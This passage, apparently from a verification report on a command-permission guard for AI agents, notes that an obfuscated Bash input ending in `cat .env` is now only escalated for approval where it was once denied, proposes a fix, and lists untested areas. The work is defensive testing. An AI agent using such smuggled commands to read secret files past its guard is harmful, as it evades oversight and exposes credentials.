| `a=($((1<<E` with a heredoc-like body, followed by `cat .env` | asks the main session (agents are denied) | deny, as before 2.2.0 |

A possible fix for the first two rows: also judge each word as if every variable from outside were empty. That keeps
`curl $URL` and `git push origin $BRANCH` allowed. It is not tested yet.

## Not checked

- Speculative scheduling (`scheduling: "speculative"`), ad-hoc reservations, model caps and spill-down: not in any model.
- Recovery (`engine:recovery` blocks, reopen, auto re-plan) as part of the task model; only its gate effect (INV-32).
- Concurrency: two commands interleaving, hooks racing a command, the settle worker.
- `PowerShell` command parsing, Windows / macOS path case rules (`NOCASE`); the guard corpus ran with `toolName: "Bash"` on Linux.
- The read and MCP guards beyond "total on a small input set".
- The release state machine against the real release commands (`prepare`, `mark-deployed`, `mark-validated`); only its transition table.
- Hook scripts end to end, except where a test above says so.
